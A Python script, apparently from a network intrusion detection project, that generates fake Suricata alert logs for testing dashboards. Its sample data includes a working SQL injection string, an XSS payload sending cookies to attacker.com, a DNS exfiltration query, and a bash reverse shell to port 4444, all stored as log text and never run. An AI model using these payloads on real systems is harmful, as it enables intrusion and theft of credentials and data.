#!/usr/bin/env python3
"""
SentinelNIDS - Realistic Suricata Alert Generator Script
Generates realistic eve.json alert records for testing, demonstrations, and dashboard validation.
"""

import json
import time
import random
import os
from datetime import datetime, timezone

import sys
sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))
from backend.config import Config

TARGET_LOG_FILE = Config.SURICATA_EVE_LOG_PATH
SAMPLE_DATA_FILE = os.path.join(Config.BASE_DIR, "sample_data", "eve.json")

SAMPLE_THREATS = [
    {
        "signature": "SENTINEL-NIDS SSH Password Brute Force Attack",
        "category": "suspicious-login",
        "severity": 1,
        "signature_id": 1000007,
        "proto": "TCP",
        "dest_port": 22,
        "payload": "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.1\nUser admin auth failed"
    },
    {
        "signature": "SENTINEL-NIDS SQL Injection Web Attack Attempt",
        "category": "web-application-attack",
        "severity": 1,
        "signature_id": 1000010,
        "proto": "TCP",
        "dest_port": 80,
        "payload": "GET /login?user=admin' UNION SELECT 1,username,password FROM users-- HTTP/1.1"
    },
    {
        "signature": "SENTINEL-NIDS Stealth SYN Scan Probe Detected",
        "category": "attempted-recon",
        "severity": 2,
        "signature_id": 1000003,
        "proto": "TCP",
        "dest_port": 443,
        "payload": "[SYN Packet Probe Flags: 0x02 Window: 64240]"
    },
    {
        "signature": "SENTINEL-NIDS Cross-Site Scripting (XSS) Payload Detected",
        "category": "web-application-attack",
        "severity": 1,
        "signature_id": 1000011,
        "proto": "TCP",
        "dest_port": 8080,
        "payload": "GET /search?q=<script>document.location='http://attacker.com/steal?c='+document.cookie</script>"
    },
    {
        "signature": "SENTINEL-NIDS DNS Tunneling / Large Subdomain Query Exfiltration",
        "category": "bad-unknown",
        "severity": 1,
        "signature_id": 1000012,
        "proto": "UDP",
        "dest_port": 53,
        "payload": "Query: a64f9b8210c9.secretdata.exfil.attacker.bin IN A"
    },
    {
        "signature": "SENTINEL-NIDS Outbound Reverse Shell Traffic (Port 4444)",
        "category": "trojan-activity",
        "severity": 1,
        "signature_id": 1000014,
        "proto": "TCP",
        "dest_port": 4444,
        "payload": "Linux victim-host 5.15.0 #1 SMP bash -i >& /dev/tcp/192.168.1.100/4444 0>&1"
    },
    {
        "signature": "SENTINEL-NIDS ICMP Large Packet Ping Sweep Detected",
        "category": "network-scan",
        "severity": 3,
        "signature_id": 1000001,
        "proto": "ICMP",
        "dest_port": 0,
        "payload": "ICMP Echo Request payload len=1472"
    }
]

SRC_IPS = ["192.168.1.105", "10.0.0.55", "185.220.101.4", "45.33.32.156", "172.16.0.42"]
DEST_IPS = ["192.168.1.10", "192.168.1.20", "10.0.0.1", "172.16.0.2"]

def generate_alert():
    threat = random.choice(SAMPLE_THREATS)
    now = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "+0000"
    
    alert_event = {
        "timestamp": now,
        "flow_id": random.randint(1000000000000, 9999999999999),
        "in_iface": "eth0",
        "event_type": "alert",
        "src_ip": random.choice(SRC_IPS),
        "src_port": random.randint(1024, 65535),
        "dest_ip": random.choice(DEST_IPS),
        "dest_port": threat["dest_port"],
        "proto": threat["proto"],
        "alert": {
          "action": "allowed",
          "gid": 1,
          "signature_id": threat["signature_id"],
          "rev": 1,
          "signature": threat["signature"],
          "category": threat["category"],
          "severity": threat["severity"]
        },
        "payload_printable": threat["payload"]
    }
    return alert_event

def main(count=30, stream=False):
    os.makedirs(os.path.dirname(TARGET_LOG_FILE), exist_ok=True)
    os.makedirs(os.path.dirname(SAMPLE_DATA_FILE), exist_ok=True)

    if stream:
        print(f"[+] Starting continuous alert stream to {TARGET_LOG_FILE} (Press Ctrl+C to stop)...")
        injected = 0
        try:
            while True:
                event = generate_alert()
                line = json.dumps(event) + "\n"
                with open(TARGET_LOG_FILE, "a", encoding="utf-8") as f_target:
                    f_target.write(line)
                    f_target.flush()
                injected += 1
                print(f"  [+] Injected alert #{injected}: {event['alert']['signature']} ({event['src_ip']} -> {event['dest_ip']})")
                time.sleep(2.0)
        except KeyboardInterrupt:
            print(f"\n[OK] Alert streaming stopped cleanly. Total injected: {injected}")
    else:
        print(f"[+] Generating {count} initial sample alerts into {TARGET_LOG_FILE}...")
        with open(TARGET_LOG_FILE, "a", encoding="utf-8") as f_target, open(SAMPLE_DATA_FILE, "a", encoding="utf-8") as f_sample:
            for _ in range(count):
                event = generate_alert()
                line = json.dumps(event) + "\n"
                f_target.write(line)
                f_sample.write(line)
                
        print(f"[OK] Generated {count} alerts in {TARGET_LOG_FILE}")

if __name__ == "__main__":
    stream_mode = "--stream" in sys.argv
    main(count=30, stream=stream_mode)
